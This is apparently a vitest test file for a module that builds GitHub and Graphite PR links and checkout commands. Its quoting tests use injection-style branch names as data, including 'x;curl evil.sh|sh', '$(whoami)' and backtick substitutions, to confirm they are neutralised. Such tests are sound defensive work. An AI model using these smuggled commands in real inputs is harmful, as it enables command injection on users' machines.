import { describe, expect, it } from 'vitest'
import {
  checkoutCommand,
  firstCommentId,
  githubFileUrl,
  localCheckoutCommand,
  messageWebUrl,
  prWebUrl,
  PROVIDER_MODE_LABELS,
  providerNote,
  resolveProvider,
  threadWebUrl,
} from './prLinks'
import type { ConvEvent } from './types'

describe('githubFileUrl', () => {
  it("anchors the file in the PR's diff by its path's SHA-256", async () => {
    expect(await githubFileUrl('https://github.com/o/r/pull/1', 'src/app.ts')).toBe(
      'https://github.com/o/r/pull/1/files#diff-841254fe75488c1bd4cd7f68f00b4be0e48dcfbc4a16b45847b68295e0e3b27b',
    )
  })
})

describe('resolveProvider', () => {
  it('follows detection on auto', () => {
    expect(resolveProvider('auto', true)).toBe('graphite')
    expect(resolveProvider('auto', false)).toBe('github')
  })

  it('lets the viewer overrule detection', () => {
    expect(resolveProvider('graphite', false)).toBe('graphite')
    expect(resolveProvider('github', true)).toBe('github')
  })
})

describe('prWebUrl', () => {
  const pr = { repo: 'acme/site', number: 4272, url: 'https://github.com/acme/site/pull/4272' }

  it('leads to the right host', () => {
    expect(prWebUrl(pr, 'github')).toBe(pr.url)
    expect(prWebUrl(pr, 'graphite')).toBe('https://app.graphite.com/github/pr/acme/site/4272')
  })
})

describe('messageWebUrl', () => {
  const pr = {
    repo: 'acme/site',
    number: 4315,
    title: 'fix(app): keep hover popover open while using a nested dropdown menu',
    url: 'https://github.com/acme/site/pull/4315',
  }
  const graphite = 'https://app.graphite.com/github/pr/acme/site/4315'
  const page = `${graphite}/fix(app)-keep-hover-popover-open-while-using-a-nested-dropdown-menu`
  const permalink = `${pr.url}#issuecomment-1`

  it('is the message’s own link on GitHub', () => {
    expect(messageWebUrl({ url: permalink, remote: { kind: 'issue_comment', id: 'IC_1' } }, pr, 'github')).toBe(
      permalink,
    )
  })

  it('falls back to the PR on GitHub without one', () => {
    expect(messageWebUrl({}, pr, 'github')).toBe(pr.url)
  })

  it.each([
    ['issue_comment', 'IC_kwDOAcMeSt8AAAABiyTsCg', 'discussion'],
    ['review', 'PRR_kwDOAcMeSt8AAAABV8dWfA', 'review'],
    ['review_comment', 'PRRC_kwDOAcMeSt8AAAABCbXpPA', 'comment'],
  ] as const)('anchors a %s the way Graphite does', (kind, id, anchor) => {
    expect(messageWebUrl({ url: permalink, remote: { kind, id } }, pr, 'graphite')).toBe(`${page}#${anchor}-${id}`)
  })

  it('opens the PR on Graphite for a description', () => {
    expect(messageWebUrl({ url: pr.url, remote: { kind: 'pull', id: 'PR_1' } }, pr, 'graphite')).toBe(graphite)
  })

  it('opens the PR on Graphite for what has no remote', () => {
    expect(messageWebUrl({ url: pr.url }, pr, 'graphite')).toBe(graphite)
  })
})

describe('threadWebUrl', () => {
  const pr = {
    repo: 'acme/site',
    number: 4272,
    title: 'feat(ui-forms): improve field validation message',
  }
  const commentId = 'PRRC_kwDOAcMeSt8AAAABCbXpPA'
  const github = 'https://github.com/acme/site/pull/4272#discussion_r1'

  it('links a code thread to its comment on Graphite', () => {
    expect(
      threadWebUrl({ thread: { kind: 'code', url: github, remoteId: 'T1' }, pr, commentId, provider: 'graphite' }),
    ).toBe(
      'https://app.graphite.com/github/pr/acme/site/4272/feat(ui-forms)-improve-field-validation-message#comment-PRRC_kwDOAcMeSt8AAAABCbXpPA',
    )
  })

  it("keeps the thread's own link without Graphite", () => {
    expect(
      threadWebUrl({ thread: { kind: 'code', url: github, remoteId: 'T1' }, pr, commentId, provider: 'github' }),
    ).toBe(github)
  })

  it('links a review thread to its review on Graphite', () => {
    expect(
      threadWebUrl({ thread: { kind: 'review_summary', url: github, remoteId: 'PRR_1' }, pr, provider: 'graphite' }),
    ).toBe(
      'https://app.graphite.com/github/pr/acme/site/4272/feat(ui-forms)-improve-field-validation-message#review-PRR_1',
    )
  })

  it.each(['main', 'description'] as const)('opens the PR on Graphite for a %s thread', kind => {
    expect(threadWebUrl({ thread: { kind, url: github, remoteId: 'PR_1' }, pr, provider: 'graphite' })).toBe(
      'https://app.graphite.com/github/pr/acme/site/4272',
    )
  })

  it('falls back to the PR for a code thread without a known comment', () => {
    expect(threadWebUrl({ thread: { kind: 'code', url: github, remoteId: 'T1' }, pr, provider: 'graphite' })).toBe(
      'https://app.graphite.com/github/pr/acme/site/4272',
    )
  })

  it('leaves nothing in the slug that could break out of the path', () => {
    const url = threadWebUrl({
      thread: { kind: 'code', url: github, remoteId: 'T1' },
      pr: { ...pr, title: 'fix: a/b?c=d#e & "f" ' },
      commentId,
      provider: 'graphite',
    })
    expect(url).toBe(`https://app.graphite.com/github/pr/acme/site/4272/fix-a-b-c-d-e-f#comment-${commentId}`)
  })
})

describe('firstCommentId', () => {
  const event = (id: string, threadKey: string, kind: ConvEvent['kind'] = 'comment') =>
    ({ id, threadKey, kind }) as ConvEvent

  it("finds the thread's first comment", () => {
    const events = [event('other', 'B'), event('push', 'A', 'push'), event('first', 'A'), event('second', 'A')]
    expect(firstCommentId({ events }, 'A')).toBe('first')
  })

  it('finds nothing on an empty thread', () => {
    expect(firstCommentId({ events: [] }, 'A')).toBeUndefined()
  })
})

describe('checkoutCommand', () => {
  const pr = { number: 7, headRef: 'pb/feat-1', isCrossRepository: false }

  it('uses the tool the repo uses', () => {
    expect(checkoutCommand(pr, 'github')).toBe('gh pr checkout 7')
    expect(checkoutCommand(pr, 'graphite')).toBe('gt get pb/feat-1')
  })

  it("uses gh for a fork, whose branch isn't on origin", () => {
    expect(checkoutCommand({ ...pr, isCrossRepository: true }, 'graphite')).toBe('gh pr checkout 7')
  })

  it('uses gh for a branch that gt would read as an option', () => {
    expect(checkoutCommand({ ...pr, headRef: '-f' }, 'graphite')).toBe('gh pr checkout 7')
    expect(checkoutCommand({ ...pr, headRef: '--x;y' }, 'graphite', '/w/web-7')).toBe(
      'gh pr checkout 7 --worktree /w/web-7',
    )
  })

  it.each([
    ['x;curl evil.sh|sh', `gt get 'x;curl evil.sh|sh'`],
    ['$(whoami)', `gt get '$(whoami)'`],
    ['`whoami`', `gt get '\`whoami\`'`],
    [`it's`, `gt get 'it'\\''s'`],
  ])("quotes a branch named %s so pasting it can't run anything", (headRef, expected) => {
    expect(checkoutCommand({ ...pr, headRef }, 'graphite')).toBe(expected)
  })
})

describe('checkoutCommand in a new worktree', () => {
  const pr = { number: 118, headRef: 'keep', isCrossRepository: false }

  it('has gh add the worktree', () => {
    expect(checkoutCommand(pr, 'github', "/w/My Code's")).toBe(`gh pr checkout 118 --worktree '/w/My Code'\\''s'`)
  })

  it('adds one for gt, which gets the branch into the folder it runs in', () => {
    expect(checkoutCommand(pr, 'graphite', '/w/web-118')).toBe(
      'git worktree add --detach /w/web-118 && cd /w/web-118 && gt get keep',
    )
  })

  it('quotes both the folder and the branch for gt', () => {
    expect(checkoutCommand({ ...pr, headRef: 'x;y' }, 'graphite', '/w/a b')).toBe(
      `git worktree add --detach '/w/a b' && cd '/w/a b' && gt get 'x;y'`,
    )
  })

  it('has gh do it for a fork', () => {
    expect(checkoutCommand({ ...pr, isCrossRepository: true }, 'graphite', '/w/web-118')).toBe(
      'gh pr checkout 118 --worktree /w/web-118',
    )
  })
})

describe('localCheckoutCommand', () => {
  const pr = { headRef: 'pb/feat-1', isCrossRepository: false }

  it('uses the tool the repo uses', () => {
    expect(localCheckoutCommand(pr, 'github')).toBe('git switch pb/feat-1')
    expect(localCheckoutCommand(pr, 'graphite')).toBe('gt co pb/feat-1')
  })

  it("uses git for a fork, which gt doesn't track", () => {
    expect(localCheckoutCommand({ ...pr, isCrossRepository: true }, 'graphite')).toBe('git switch pb/feat-1')
  })

  it("quotes the branch so pasting it can't run anything", () => {
    expect(localCheckoutCommand({ ...pr, headRef: '$(whoami)' }, 'github')).toBe(`git switch '$(whoami)'`)
  })
})

describe('PROVIDER_MODE_LABELS', () => {
  it('names every mode', () => {
    expect(PROVIDER_MODE_LABELS).toEqual({ auto: 'Auto', graphite: 'Graphite', github: 'GitHub' })
  })
})

describe('providerNote', () => {
  it('says the provider was detected when the mode is auto', () => {
    expect(providerNote('graphite', 'auto')).toBe('Graphite, detected')
  })

  it('says the provider was set by hand otherwise', () => {
    expect(providerNote('github', 'github')).toBe('GitHub, set by hand')
  })
})
